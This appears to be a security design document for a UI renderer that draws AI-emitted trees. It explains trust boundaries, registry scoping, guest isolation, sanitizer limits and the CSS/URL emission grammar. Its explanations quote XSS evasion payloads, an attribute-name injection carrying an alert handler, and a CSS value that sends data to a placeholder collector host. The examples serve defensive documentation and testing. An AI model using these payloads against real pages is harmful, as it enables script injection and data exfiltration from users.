`NodeKind.Custom(moduleId, componentId, props)` dispatches through `IFuaranRuntime.TryRenderCustom`. When a host has called `MutableRuntime.RegisterCustomRenderer(moduleId, componentId, closure)`, the registered closure is invoked with the props map and returns a `RenderedElement` (a React element; Feliz-authored renderers convert through `Fuaran.UI.Renderer.Feliz`) that the renderer places verbatim. The renderer does NOT police the closure's output.

**This is by design.** The custom-renderer registry is a host extension surface for renderers the language tier doesn't ship (a Fuaran-native Mermaid renderer, a Lottie wrapper, a host-specific business widget). The closure is consumer-authored F# code, not AI-emitted markup. Wire-decode (`Fuaran.UI.Ops.JsonDecode`) cannot construct a closure — `NodeKind.Custom` carries only `moduleId` / `componentId` / `props`, and the closure is looked up at render time from the host-controlled registry.

**The same boundary applies to the server renderer (Phase 141).** `Fuaran.UI.Renderer.Server`'s `Registry.register (moduleId) (componentId) (closure)` registers a `Map<string, JsonValue> -> Markup` closure (a `Feliz.ViewEngine` element before Phase 2515); the server `Custom` arm invokes it verbatim and does NOT police its output — identical posture to the client `RegisterCustomRenderer`. The host owns + escapes its own server HTML. The bounded-escape `ContentHash` (Phase 70) is verified on the server path per its `HashStrictness` (a `StrictReplay` / `Enforced` mismatch routes to a labelled error placeholder and does NOT invoke the drifted renderer). See `docs/SSR.md` "Custom-renderer registry".

### The DOM-mount form (Phase 2513)

A `Custom` renderer takes one of two forms, and the second widens what crosses the boundary. The form above returns an element the renderer places. The **DOM-mount form** (`CustomDomMount`, registered with `CustomRendererRegistry.RegisterDomMount` / `RegisterDomMountInScope`) is handed a live DOM element already in the document — a `div` the renderer created and emptied — together with the props map, and owns that element's children until its `Dispose` returns; it receives every later props map through `Update`. So host code runs after the commit, against the document, rather than only during the render. A DOM mount is unrelated to `NodeKind.Mount` (below): the shared word is the only connection.

It is mediated by the same two things as the element form and by nothing new:

- **Scope and hash.** It lands in the same scope-keyed table, so a tree reaches it only from the scope it was registered for; the `ContentHash` check runs before the renderer builds its element, and a refusal means `Mount` is never called.
- **Failures are routed, not swallowed.** A `Mount` or `Update` that throws is reported as a render failure, the widget is released, and the node shows the enclosing boundary's fallback or the labelled failure placeholder. A `Dispose` that throws is reported as a warning.
- **The server emits only the declared fallback.** The mount cannot run on the server, so `Registry.registerDomMount` / `registerDomMountInScope` (via `Registry.domMountFallback`) emit `Fallback props` as **escaped text** in a bare `div`, with no script and no handler, whatever the props hold. The client emits the same text before the mount runs, never parsed as markup; a hydrating client empties the element and mounts the widget there.

What is **not** claimed: a DOM mount is confined to its element **by convention only**. The element is a reference into the live document, so the widget can read and write anything the page can, reach past its element, add window listeners or load script. That `Dispose` releases what `Mount` created is the widget's promise, not something the renderer checks. The widget owns the escaping of everything it writes into the DOM — rules 1–4 below apply to it exactly as to the element form, with `textContent` in place of `prop.text`.

### What the registry scoping and `ContentHash` do and do NOT protect (Phase 783)

Two clarifications the earlier text left implicit, both of which had been read the strong way.

**The registry is scope-constrained, and it was not before.** Until Phase 783 the registry was one
process-wide dictionary keyed on `(moduleId, componentId)` **taken straight off the wire**, so any
decoded tree could invoke any renderer registered anywhere in the process, with attacker-chosen
props. A renderer registered for a privileged admin surface was reachable from a tree rendered on a
public one — a confused deputy, and the "the closure is consumer-authored, not AI-emitted" argument
above did not address it: the CLOSURE was trusted, but WHICH closure ran was chosen by the tree.

The key now carries the render scope on both renderers. `None` is the root scope, where the unscoped
`Register` / `register` land; a host separates surfaces by rendering under distinct scopes
(`Render.renderWithSourcesInScope` client-side, `ServerRenderContext.Policy.Scope` /
`Render.renderWithInScope` server-side) and registering with `RegisterInScope` /
`Registry.registerInScope`. Lookup does **not** fall back across scopes — a fallback would make the
scoping advisory, which is indistinguishable from not having it. A mounted guest already renders
under its own scope, so a guest reaches only what was registered for it.

**`ContentHash` is drift detection, not authentication — and cannot be authentication.** The tree
supplies its own hash record, so a match proves only that whoever wrote the tree knew the registered
renderer's hash. Two bypasses followed from reading it as more than that, and both are closed:

- **Omitting the hash** classified as `NoTreeHash`, which shared a render branch with `Match` and
  rendered **silently** — the cheapest route past verification was to skip it. Under an enforcing
  host floor, an unverifiable hash is now a refusal.
- **Declaring a lenient strictness** worked because strictness was read from the *tree's own* record,
  so an attacker who did declare a hash chose `AdvisoryWarning` and got warn-then-render. Strictness
  is now a **host floor** (`CustomHash.installCustomHashFloor`) that a tree may only tighten.

Since Phase 1550 the floor defaults to `Enforced` (`CustomHash.DefaultCustomHashFloor`), so a
mismatch is refused with no host configuration at all; the permissive posture is a host act,
reached by name with `installCustomHashFloor AdvisoryWarning`. Either way a tree cannot talk its
way underneath the host's choice.

**The closure's OUTPUT remains unpoliced, deliberately.** That is the host trust boundary and it has
not moved. What Phase 783 changed is who may cause a given closure to run.

The contract for hosts implementing custom renderers:

1. Treat `props : Map<string, JsonValue>` as untrusted AI-emitted data.
2. Escape any prop value before inserting it into HTML attributes, text, or URLs.
3. Use React's typed prop setters (`prop.text`, `prop.value`, …) where possible.
4. If the renderer reaches past React's typed surface (`dangerouslySetInnerHTML`, `prop.custom`, raw `href`), apply `Fuaran.UI.Renderer.Sanitize.*` or an equivalent.

Custom renderers that ship with Fuaran (`Fuaran.UI.Renderer.AgAdapter`, `AgChartAdapter`, `AgGridAdapter`, `VisAdapter`) follow this contract; third-party host renderers MUST follow it too.

### Typed Custom-payload contracts (Phase 164)

`CustomContract<'Props>` (in `Fuaran.UI`) is a host-side façade over the same escape hatch — it does **not** move the trust boundary. The boundary is unchanged: the host's render fn still owns and escapes its own output, exactly as above. What the contract changes is the *input* seam. Instead of hand-maintaining four things that must agree — the prop bag the tree encodes, the client decode, the server decode, and the Phase-70 content hash — a contract is defined once and yields all four:

```fsharp
open Fuaran.UI

type Sparkline = { Points: string }

let sparklineContract : CustomContract<Sparkline> =
    CustomContract.create
        "sample" "sparkline-svg"
        (fun p -> Map.ofList [ "points", JsonValue(box p.Points) ])   // encode
        (fun bag ->                                                    // decode
            match Map.tryFind "points" bag with
            | Some (JsonValue v) -> Ok { Points = string v }
            | None -> Error (CustomDecodeError.forKey "points" "missing"))
        { Points = "" }                                                // schema sample (key-set only)
        []                                                             // exposed node ids
        HashStrictness.StrictReplay

// Typed node — the prop bag can never be malformed; the derived hash is stamped:
let node = Custom.node "spark-1" sparklineContract { Points = "0,1 2,3" }

// One value drives BOTH registries (client + server):
clientRegistry.RegisterContract(sparklineContract, fun (p: Sparkline) -> (* ReactElement *) )
let serverReg = Registry.registerContract sparklineContract (fun (p: Sparkline) -> (* element *)) Registry.empty
```

Security-relevant properties:

- **The render fn receives typed, decoded `'Props`, not the raw `Map<string, JsonValue>`.** It still treats those values as untrusted AI-emitted data and escapes them on the way to HTML (rules 2–4 above are unchanged).
- **A malformed payload is debuggable, not a blank box.** A decode failure (`CustomDecodeError`) routes to a labelled `fuaran-custom-decode-error` placeholder that names the failing key (`data-fuaran-custom-decode-error="<key>"`) and emits a diagnostic on both pipelines — it never silently invokes the render fn with bad data.
- **The content hash is derived from the declared shape, not hand-typed**, so the Phase-70 bounded-escape verification (`StrictReplay` / `AdvisoryWarning` / `Enforced`) is honoured with no opportunity for a stale hand-set hash to drift from the registered renderer.

### The `Mount` boundary (Phase 783)

`NodeKind.Mount` is described as an isolation boundary. For an **authored** tree it was; for a
**decoded** one it was not, in two ways, both now closed:

- **The guest received the host's runtime unwrapped** when no `GuestSeam` was installed. A guest is
  foreign content and `MountSpec.Capabilities` is documented as "a request, not a grant", so the
  no-policy default granting everything was the exact inverse of the declared posture. With no seam
  the guest now receives a `Runtime.UnprivilegedGuestRuntime`: every capability refused, every
  refusal recorded through the host's `Warn` channel, `CanDispatch` false, no custom renderers in any
  scope, and no nested guest loading (so a guest cannot mount its own guests to climb back out).
- **`ChannelDirection` is a REQUIRED wire field**, so a hostile tree simply wrote `TwoWay`. `OutOnly`
  was only the default of the *authoring* smart constructor, and no host-side clamp existed — which
  made `Types.fs`'s "OutOnly, the default, safe for untrusted guests" true of authored trees and
  false of wire ones. The renderer now clamps every mount to `OutOnly` and records the downgrade;
  `TwoWay` is a host grant (`GuestSeam.GrantTwoWay`), never a wire-declared property.

The clamp is at the RENDERER, not the decoder, deliberately: the decoder preserves what the wire
said, so canonical round-trip and the shared conformance corpus are untouched, and the host's own
policy decides what is honoured.

**Two-way needs the declaration AND the grant (Phase 2135).** A guest channel is `TwoWay` only when
the mount declared `TwoWay` AND the host's `GuestSeam.GrantTwoWay` granted it; either alone yields
`OutOnly`. The renderer consults `GrantTwoWay` only for a mount that declared `TwoWay`, so a seam that
grants unconditionally cannot upgrade a mount that never asked for two-way. Before this phase the
renderer asked the seam for every mount, so an `OutOnly` mount under a granting seam was upgraded.
The TypeScript renderer had already moved to declared-and-granted (Phase 2077), so the same tree under
the same seam produced different channels on the two hosts. A tree vetted on one host must mean the
same thing on another. This sentence is the rule a further host ports, and the .NET tests
(`RenderEntrySeamTests.fs`, "Mount guest capability seam") and the TypeScript parity oracle
(`mountGuestPrivilege.test.tsx`) cite it.

**A first-party child is granted its host's runtime, and nothing else is (Phase 3176).**
`Fuaran.UI.MVU`'s `Children` places a host's own children through this same `Mount`, and its adapter
(`Children.install`) installs a `GuestSeam` and a guest-sources hook (`Render.installGuestSources`),
each composed over the one the host installed first. A scope id is a name any mount may write, so no
grant rests on the scope id alone. Each of the three grants requires exactly this:

- **The host's runtime, unwrapped** (`WrapRuntime`): the mount's scope is one a placement
  (`Children.place`) recorded for a child that is live now, AND the runtime the mount is drawn under
  is the loader itself (the runtime `Children.runtime` made, not one wrapping it). The renderer loaded
  the guest's tree from that runtime for that scope, and the loader answers a live child's scope with
  the tree the placement recorded and nothing else, so the tree drawn is the child's own: the host's
  code, compiled into the host, whose effects are its host's to perform.
- **A bubble not passed to the host's earlier gate** (`GateBubble`): the runtime grant above, made for
  THIS mount. `GuestSeamContext` carries no runtime and no tree, so the adapter's `WrapRuntime`
  records its verdict keyed by the identity of the context value the renderer hands it, and
  `GateBubble` uses that verdict only when it is handed the same value, once. The renderer asks
  `WrapRuntime` first and hands both the one value (pinned in `StateStoreScopingTests.fs`); a
  `GateBubble` call that does not pair finds no verdict and is gated, so a change in that order fails
  closed. A placement's bubble wraps the child's message as the host's own child case, carrying the
  child's id and incarnation, and the host's composition decides whether to accept it.
- **The child's own binding sources** (the guest-sources hook): the mount's scope is a live child's,
  AND the tree the `Mount` arm is about to draw is, by reference (`obj.ReferenceEquals`, never
  structural or boxed equality), the tree the placement recorded. The hook is handed that tree for
  this reason.

A first-party child's channel stays `OutOnly`: no mount naming a live child's scope is granted
two-way, whatever runtime draws it. Every other guest, including a tree drawn under a live child's
scope by a runtime that is not the loader, is decided by the seam the host installed before the
adapter (its runtime, its bubble gate, its sources hook), and with none it is unprivileged as above,
reads its host's sources, and its bubble is the mount's own `OnBubble`, run in the context that drew
the mount, as for any guest with no seam installed. The grants follow the registration, never the
mount's declared `Capabilities`, which a placement leaves empty, and they end when the child does: a
child dropped, or placed again at a new incarnation, is no longer live under its old scope, and that
scope's state store is disposed.

**What remains, and why it is acceptable.** A tree drawn under a live child's scope by a runtime that
is not the loader still shares that scope's STATE STORE, as any two mounts naming one scope do
(Phase 266: a scope's store is addressed by its id). Only a loader the host wrote can draw such a
tree, because a guest's runtime loads guests only as its host's policy allows: an unprivileged
guest's runtime loads none, so a `Mount` naming a live child's scope inside an unprivileged guest
draws the mount's empty state, not the child. A host whose earlier seam hands a guest its own runtime
has granted that guest everything the host can do, including drawing the host's children; such a
nested child is then first-party in its own right, because the tree drawn is still the one its
placement recorded. A host that draws foreign trees through a runtime of its own must not answer a
`mvu-child:` scope with them.

## `sanitizeMarkdownHtml` is a floor over escaped-by-construction input, not a general sanitizer (Phase 303)

`Sanitize.sanitizeMarkdownHtml` is a **public** binding, but its correctness rests on a precondition: its
only intended input is the Fuaran GFM renderer's own already-escaped output (`Markdown.toHtml`). It is an
approximate sweep — its tag tokenizer models no comment, raw-text or entity context, and its scheme
sweep matches substrings — which is sound for the renderer's narrow output shape but **bypassable on arbitrary
untrusted HTML**. Do not call it as the sole sanitizer for HTML from an untrusted source: route such input
through a real sanitizer (DOMPurify-class) first, then (optionally) this floor as defence-in-depth. The
precondition is now stated loudly at the binding's doc-comment.

### Adversarial floor corpus (Phase 214)

The substring sweep's *intended floor* is now pinned behind an adversarial corpus
(`Fuaran.UI.Tests/SanitizeTests.fs`, "Phase 214 — adversarial floor corpus") so a future edit cannot
silently weaken it. The corpus is scoped to the sweep's assumed input shape — the Fuaran GFM
renderer's already-escaped-by-construction output (`Markdown.toHtml`). (Historically the assumed shape
was the npm `marked` library's output; since Phase 292 it is the deterministic in-repo GFM renderer.
The floor's job is unchanged — the framing is what moved.)

**The floor (what the sweep guarantees against the assumed shape).** No live *open* dangerous element
(`<script>` / `<iframe>` / `<object>` / `<embed>` / `<form>` / `<link>` / `<meta>`), no inline `on*=`
event handler, and no `javascript:` / `vbscript:` URL survives — even under the evasion classes a
substring stripper is weakest against:

- **Nested / double / split tags** (`<<script>`, `<scr<script>ipt>`, `<script><script>…`,
  `</scr<script>ipt>`). The sweep loops, so no live *open* tag is ever reconstructed. Substring
  recombination can leave a stray *close* token (`</script>`) or residual plain text — both inert
  (browsers ignore orphan close tags and never execute text nodes); the floor is "no live open tag",
  not "byte-clean output".
- **Case + whitespace variants** on the open tag (`<ScRiPt>`, `<script >…</script >`, tabs/newlines
  inside the tag) — stripped case-insensitively; a spaced close falls back to open-tag removal.
- **Malformed nesting** (unbalanced open with no close, open tag with no `>`) — the open tag or the
  tail is removed.
- **`on*=` handlers** — unquoted, attr-joined, newline-separated, slash-separated, spaced-`=` and
  upper-case handlers are stripped with their values; a legitimate `data-on*` key is *not* a false
  positive, and neither is on-text in an attribute value or in text (" online" in an `aria-label`).
  Since Phase 2804 the strip tokenizes each tag and decides on the attribute NAME: a tag opens only at
  `<` or `</` followed by an ASCII letter, and a quoted value that runs into a `<` is not trusted as a
  value, so the strip can remove more than a browser parses, never less. The TypeScript renderer runs
  the same scan, byte for byte.
- **`javascript:` / `vbscript:`** — case variants neutralised to `about:blank`; the substitution
  inserts `about:blank` so interleaved schemes cannot recombine.

**The non-goals (deliberately out of scope — the sweep is not a parser).** These evasions are only
reachable on *arbitrary untrusted HTML* outside the assumed shape, where the GFM renderer's own
escaping and `sanitizeUrl` already neutralise them upstream. They are pinned in the corpus at their
*actual* (uncaught) behaviour so the boundary is honest, **not** fixed by growing the substring
stripper into an HTML parser (Phase 214 task 3):

- **Intra-scheme whitespace / control chars** (`java\tscript:`) — the markdown sweep does not normalise
  them, but `sanitizeUrl` (which the renderer applies to every href) does, returning `None`.
- **Entity- or numeric-encoded schemes** (`&#106;avascript:`) — the sweep does not HTML-decode before
  matching.
- **Slash-separated attributes** (`<a/onclick=…>`) were a non-goal until Phase 2804, whose handler
  strip separates attributes on `/` as the HTML tokenizer does; the case is now pinned as stripped.

**The host-owned ceiling.** For HTML from an *untrusted* source outside the assumed shape, the host
MUST layer a real DOMPurify-class sanitizer first; this floor is defence-in-depth on top of that, not a
substitute for it. The floor is what Fuaran's renderer guarantees; the ceiling is the host's to raise.

## Opt-in raw-HTML seam

There is no `Trust.raw` opt-in in the current renderer surface. The renderer's posture is **default-deny**: every string-to-DOM seam is sanitized or React-escaped. Hosts that need raw HTML in a specific renderer slot do so through the `NodeKind.Custom` registry — registering a custom renderer is the documented opt-in.

If a future phase introduces a typed `Trust.raw : string -> RawHtml` constructor for in-tree raw-HTML emission (e.g. for app-authored prose chunks the AI never touches), that constructor MUST live in `Fuaran.UI.Defaults` or `Fuaran.UI` (NOT in the renderer), MUST be excluded from the §4d JSON wire decode, and MUST be flagged by the validator as a consumer-only authoring shape with the same posture as `Node.withExtraAttribute`'s "AI-opaque" note.

## Validator coverage

The `Fuaran.UI.Validator` build-time AST walker emits `FUARAN060` (Warning) when it sees a `Node.withExtraAttribute` call whose key argument is a string literal that violates the data-* / aria-* prefix rule OR matches a known dangerous prefix (`on*` event handlers, `style`). Build-time signal complements the render-time floor: authors catch the mistake at compile time instead of relying on the renderer to silently drop the attribute.

The validator does NOT walk the typed tree's record-with bypass (`{ node with ExtraAttributes = ... }`) — that surface is the AI-opaque hatch by design, and the render-time `Sanitize.sanitizeExtraAttributes` filter is the floor that catches it.

## Test coverage

`Fuaran.UI.Tests/SanitizeTests.fs` (Phase 56) pins:

- Script-tag injection through `Markdown.toHtml` is neutralised.
- `onclick=`, `onerror=`, `onload=` attributes are stripped from markdown HTML.
- `javascript:` / `vbscript:` URLs in markdown anchors are replaced with `about:blank`.
- `Node.ExtraAttributes` keys that don't match data-* / aria-* are dropped at render time even when the smart-ctor gate is bypassed.
- `on*=` keys are rejected even if hand-built into the map.
- `style` is rejected.
- **Attribute-name injection (Phase 788)** — a prefix-valid key that terminates its own name
  (`data-x=1 onmouseover=alert(document.domain) z`) is rejected, as are keys carrying quote
  characters, angle brackets, `/`, whitespace or control bytes; a surviving key is emitted trimmed.
  `Fuaran.UI.Renderer.Server.Tests/ServerRenderTests.fs` pins the same payload on the **real emitted
  HTML string** for the SSR path, each negative assertion paired with a positive control proving the
  `ExtraAttributes` emission path is live, plus a go-red self-test showing that the same payload
  handed straight to `prop.custom` *does* produce the live handler — so the gate is demonstrably
  what neutralises it.
- `CellKindErased.Link` with a `javascript:` href resolves to `about:blank`.
- Legitimate `data-cy` / `aria-describedby` keys pass through unchanged (Phase 12.F + Phase 12.I regression floor).
- Legitimate http / https / mailto / tel hrefs pass through unchanged.
- **The adversarial floor corpus (Phase 214)** pins the markdown-HTML sweep against nested / double /
  split-tag, case + whitespace, and malformed-nesting evasions (the floor holds: no live open
  dangerous tag survives), and pins the documented non-goals (intra-scheme whitespace, entity-encoded
  schemes) at their actual uncaught behaviour — see "Adversarial floor
  corpus (Phase 214)" above.

`Fuaran.UI.Tests/TrustedTypesTests.fs` (Phase 1546) pins the policy:

- Every raw-HTML sink in `src/Fuaran.UI.Renderer/` takes its value from the policy, read from the
  sources rather than from a list kept beside them, with a non-vacuity assertion so a scan that
  stopped matching cannot pass quietly.
- `SANITIZATION.md` names the policy and the directive, so the contract and the code cannot drift.
- The floor rewrites none of the renderer's own payloads (rendered markdown, chart SVG with and
  without the provenance document, MathML, the theme stylesheet), each built by the real emitter.
- The floor still strips a script element, a meta refresh, an inline handler and a `javascript:` URL.
- A dangerous element name matches only at a tag-name boundary: `<metadata>` and `<linearGradient>`
  survive intact, while every real spelling of `<meta>` / `<link>` / `<script>` / `<iframe>`, and a
  truncated open tag at end of input, are still refused.

## The emission grammar for string-typed slots (Phase 1523)

A handful of wire slots are typed `string` and carry a grammar the type does not state: a CSS
track-list (`BoxLayout.Grid.templateColumns`), a CSS colour or paint (`DrawStyle.fill` / `.stroke`),
a raw CSS value (a theme's `ColorVar.CssRaw`), a URL (`Link.href`, `Image.src`, `Action.Navigate`'s
route), and the two anchor token slots (`Link.target`, `Link.rel`). Nothing about `string` says which
of those a value is, so nothing about `string` refuses a value that is the wrong one.

Until this phase each rule lived at its own EMISSION SITE, per renderer, per arm, by hand. Two
consequences followed and both were observed.

**The hosts disagreed.** Four server renderers concatenated `templateColumns` into
`style="grid-template-columns:…"` with no rule at all, while the React client assigned a style
OBJECT — where the browser silently drops an invalid value. So
`"1fr;background:url(https://collector/?d=…)"` closed the declaration, opened a second one the
document never wrote, and fetched on RENDER, with no user act, outside the egress policy that governs
every `href` and `src` in the same document; and it did nothing at all in the client. A tree vetted
on one host was not safe on another, which is the one property the wire format exists to provide.

**The refusal was invisible.** A rule applied at render time runs after decode, after `validate`,
after the op-stream persisted the tree and after the AI-tools surface introspected it. A model that
emitted a `javascript:` href was told nothing, the demand loop counted nothing, and a HEADLESS
consumer — one that decodes and persists without ever rendering — met no floor whatsoever.

So the grammar is declared ONCE, in
[`src/Fuaran.UI/EmissionGrammar.fs`](src/Fuaran.UI/EmissionGrammar.fs), beside `WireLimits` and for
the same reason: it is a PROTOCOL rule, not a renderer implementation detail. `PreEmitValidate`
consults it (FUARAN142–146, so the emitter sees the refusal), `Renderer.Core.Sanitize` re-exports it
under its established names (so a decoded tree that never met the pre-emit pass still meets the
floor, and no emission site's call had to be renamed), and the py / go / rs / ts hosts carry a copy
of the same rule verified by their own corpora.

### The rules, and why two are denylists and three are allowlists

- **CSS value — a character denylist** (`;`, `{`, `}`, `\`, C0/DEL) plus two functions refused by
  name (`url(`, `expression(`). A CSS value's grammar is genuinely open — the property set grows, the
  function set grows, and a positive list would refuse `clamp()` the day CSS shipped it — while the
  set of characters that let a value LEAVE its declaration is small, stable and enumerable. The
  backslash is CSS's own escape introducer, so refusing it is what makes the rest of the list total.
  **What it does not promise:** it is not a CSS parser, and says nothing about whether the surviving
  string is a VALID value. An invalid value is dropped by the browser's own parser — a rendering
  defect, not a security one. Applied to `templateColumns` at every grid arm and to
  `ColorVar.CssRaw`, whose output lands in a `:root { … }` block inside a `<style>` element.
- **SVG paint — a closed colour grammar** (`#rgb` / `#rrggbb` / `#rrggbbaa`, a bare CSS ident, or a
  call to one of the named colour functions). A paint slot needs a POSITIVE grammar where a generic
  CSS value does not, and that asymmetry is the finding: `url(https://collector/x)` contains no
  forbidden character, and in an SVG `fill` it names a paint server the user agent FETCHES. A refused
  paint emits `"none"` rather than an empty value, because an EMPTY `fill` inherits the enclosing
  group's paint instead of clearing it. The ident arm is what admits every named colour: enumerating
  keywords instead refuses `steelblue`, and that failure mode is silent — the shape is repainted, not
  reported — while an ident can neither fetch nor leave its declaration.
- **URL scheme — an allowlist**, moved here from the renderer so a headless consumer meets it.
  Unchanged in what it admits; what changed is where it can be consulted.
- **`Link.target` — closed to `_self` / `_blank`.** `_parent` and `_top` are meaningful only when the
  document is FRAMED, and a framed Fuaran document navigating its embedder is frame-busting the
  embedding host did not consent to; a NAMED frame addresses a browsing context by name, so a decoded
  tree can navigate a window it did not create and whose contents it cannot see. An unrecognised
  value is OMITTED rather than degraded to `_self`: the two are the same navigation, and omitting says
  truthfully that the document declared nothing this renderer could honour.
- **`Link.rel` — a closed token set, with `noopener noreferrer` FORCED on `_blank`.** The one
  deliberate absence is `opener`, which re-enables `window.opener` on a `_blank` link, handing the
  opened document a live reference to the opening one. Browsers imply `noopener` there, which is
  exactly why the omission was dangerous rather than untidy: the behaviour is a user-agent DEFAULT,
  an explicit `rel="opener"` overrides it, and no document can know its reader's version floor.
  Emitting the tokens makes the property a fact about the document rather than about the user agent.
  The result is ORDERED — surviving declared tokens first, then the forced pair — so two hosts given
  one document emit one byte sequence.

**The WIRE is not narrowed.** No decoder refuses a `target` or `rel` it accepted before; what changed
is what every renderer EMITS. Narrowing the wire is a §4b amendment carried as a proposal —
[`docs/proposals/link-target-rel-narrowing.md`](docs/proposals/link-target-rel-narrowing.md) — with
its reject vectors written out there rather than added to the shared corpus, because a corpus vector
that every conformant host currently accepts would fail every host on the day it landed.

### The refusal is marked in the document

A refused CSS value emits `data-fuaran-css-refused="<slot>"` on the element that carried it, so the
refusal is visible in the DOM rather than only in a log — the posture `data-fuaran-egress-refused`
already keeps. The marker carries the SLOT name and never the value, for the reason the egress marker
gives: a refused value is the payload.

## The resume envelope's model is script-escaped unconditionally (Phase 1523)

`Renderer.Server/Resume.fs`'s `encodeEnvelope` embedded the host-supplied `modelJson` verbatim, on the
reasoning that the host owns its own escaping. A host serialising its own model does own its JSON —
but nothing about correct JSON keeps a string value from containing `</script`, and this string is
spliced inside a `<script>` element, where the HTML parser looks for that sequence BEFORE any JSON
parser sees the content. A model carrying it in any string field terminated the block and put the
remainder of the envelope into the document as markup: an injection whose source is whatever data the
host happened to serialise, which on a user-content-bearing model is user input.

It is now escaped with the module's own `<` / `>` / `&` rewritten to their JSON unicode escapes,
unconditionally, exactly as every other value the envelope embeds already was. The escape is sound
for the same reason it is sound elsewhere: those three characters occur in JSON only inside string
literals, and every JSON parser reads the escapes back as the characters they name — so the
structured data is unchanged and only the HTML parser is disarmed.

## `DocumentShell` attribute NAMES (Phase 1523, the 788 class ported)

`Fuaran.UI.Giraffe`'s `Document.render` builds the `<html>` and `<body>` open tags by string
concatenation rather than through the element builder, so the attribute-name gate the rest of the renderer
gets for free had to be applied by hand — and was not. The VALUE side was escaped; the NAME was
written verbatim, and HTML has no escape for an illegal character in an attribute name: a space
inside one simply starts a NEW attribute and an `=` starts its value. A `HtmlAttributes` key of
`data-x=1 onload=alert(1) z` was therefore not a mangled name but three attributes, one of them a
live event handler, on the document's own `<html>` element. Names now pass `Sanitize.isSafeAttributeName`
and a failing one is DROPPED — the only correct response, because there is nothing to escape to: a
dropped attribute is a missing attribute, which is visible, where a mangled one would be a different
attribute, which is not.

**What this rule is not.** It is the structural class, not an event-handler denylist. These two
attribute bags are HOST-authored rather than tree-authored, so a host that writes `onclick` on its
own `<body>` has written the script it wanted. The TREE-authored bag is a different seam with a
stricter rule (`isAllowedExtraAttributeKey`: `data-*` and `aria-*` only).

## Apply-time tree limits (Phase 1527, corrected by Phase 2141)

Not a string-to-DOM seam, but the same threat model one step earlier: an AI emits OPS as well as
trees, and an op stream is untrusted input to the apply engine. The decoder refuses a document past
`WireLimits.MaxDepth` or `MaxNodes` (WIRE_FORMAT §21); `Apply.apply` refuses an op whose RESULT would
be past either, with `ApplyErrorCode.LimitExceeded`, so a stream of individually small ops cannot
assemble a tree that no host — this one included — could decode or render.

**What is checked.** Every op that puts a node into the tree — read from what the op carries
(`TreeOp.inserted`), not from its ids, so a payload whose ids repeat is counted node by node:
`InsertChild`, `ReplaceRoot`, an `EditNode` whose new kind holds children, and an `UpdateState` that
attaches `onLoading` / `onEmpty`. And `MoveNode`, for depth: it adds no node, but moving one legal
branch under the leaf of another stacks two depths that each passed. A `Batch` is checked when any
member is. The check runs on the result of the whole op, so a `Batch` that crosses the line is refused
entire and leaves the tree as it was.

**What is not claimed.**

- **Ops that cannot grow the tree are not walked.** `UpdateProp`, `ReplaceBinding`, `UpdateStyle`, `PatchStyle`, `UpdateAccessibility`, `UpdateTooltip` and `AppendText`
  carry no node (`UpdateProp` refuses every node-valued field), `RemoveNode` shrinks and
  `ReorderChildren` permutes. They apply to a tree that is already over a limit, deliberately:
  refusing them would strand a tree they did not create, and they are the ops that can bring it back.
- **Only the two node-tree limits are re-checked at apply time.** The string, expression, row and
  document-byte limits bound what the op decoder accepts; apply does not re-measure them.
- **Duplicate ids are not this guard's concern.** It counts nodes whatever their ids are, so a
  repeated id neither hides a node from it nor is refused by it.
- **This is the guarantee of the .NET, Go, Rust, TypeScript and Python engines** (`LimitExceeded` on
  the same inputs, certified by the shared `apply/limits-apply.json` corpus family; the TypeScript
  engine since Phase 2161, `@fuaran-ui/ops` 0.30.0, and the Python engine since Phase 2171, 0.9.0).
  A host on an earlier release of either of those two engines enforces no apply-time limit and must
  bound the result itself, or re-decode it.

## Reference

- [`src/Fuaran.UI/EmissionGrammar.fs`](src/Fuaran.UI/EmissionGrammar.fs) — the emission grammar for string-typed slots (Phase 1523): the rule every host's copy agrees with, consulted pre-emit and re-exported at every emission site.
- [`src/Fuaran.UI.Renderer.Core/Sanitize.fs`](src/Fuaran.UI.Renderer.Core/Sanitize.fs) — implementation (shared by the client and server renderers).
- [`src/Fuaran.UI.Renderer/TrustedTypes.fs`](src/Fuaran.UI.Renderer/TrustedTypes.fs) — the `fuaran-renderer` Trusted Types policy every client raw-HTML sink mints through.
- [`src/Fuaran.UI.Renderer.Core/Csp.fs`](src/Fuaran.UI.Renderer.Core/Csp.fs) — the strict-CSP mode (Phase 1545): the posture, the shared declaration builders both renderers hash, the generated-class derivation, the per-render collector and its raw-`<style>` content floor.
- [`src/Fuaran.UI.Renderer.Server.Tests/StrictCspTests.fs`](src/Fuaran.UI.Renderer.Server.Tests/StrictCspTests.fs) — the strict-mode proof in emitted bytes, with the go-red twin for both detectors.
- [`src/Fuaran.UI.Tests/StrictCspParityTests.fs`](src/Fuaran.UI.Tests/StrictCspParityTests.fs) — the cross-tier lock on the generated class name.
- [`src/Fuaran.UI.Tests/SanitizeTests.fs`](src/Fuaran.UI.Tests/SanitizeTests.fs) — XSS-payload corpus.
- [`src/Fuaran.UI.Tests/TrustedTypesTests.fs`](src/Fuaran.UI.Tests/TrustedTypesTests.fs) — the sink-inventory scan, the floor's invariance over the renderer's own payloads, and the tag-name-boundary cases.
- [`src/Fuaran.UI.Renderer.Server.Tests/ServerRenderTests.fs`](src/Fuaran.UI.Renderer.Server.Tests/ServerRenderTests.fs) — SSR attribute-name-injection assertions on the emitted HTML string.
- [`src/Fuaran.UI.Renderer.Server.Tests/EmissionGrammarRenderTests.fs`](src/Fuaran.UI.Renderer.Server.Tests/EmissionGrammarRenderTests.fs) — the emission grammar in emitted bytes, each refusal with its allow twin.
- [`docs/proposals/link-target-rel-narrowing.md`](docs/proposals/link-target-rel-narrowing.md) — the §4b amendment proposal for narrowing `Link.target` / `Link.rel` on the WIRE.
- [`src/Fuaran.UI.Ops.Tests/ApplyLimitTests.fs`](src/Fuaran.UI.Ops.Tests/ApplyLimitTests.fs) and [`LimitsApplyCorpusTests.fs`](src/Fuaran.UI.Ops.Tests/LimitsApplyCorpusTests.fs) — the apply-time limit refusals per op, each with its at-the-limit twin, and the shared corpus family.
- [`STABILITY.md`](STABILITY.md) — language-tier stability policy (which surfaces are stable).
- [`docs/VALIDATOR-MANIFEST.md`](docs/VALIDATOR-MANIFEST.md) — validator codes including FUARAN060.
- [`CLAUDE.md`](CLAUDE.md) — repo conventions.
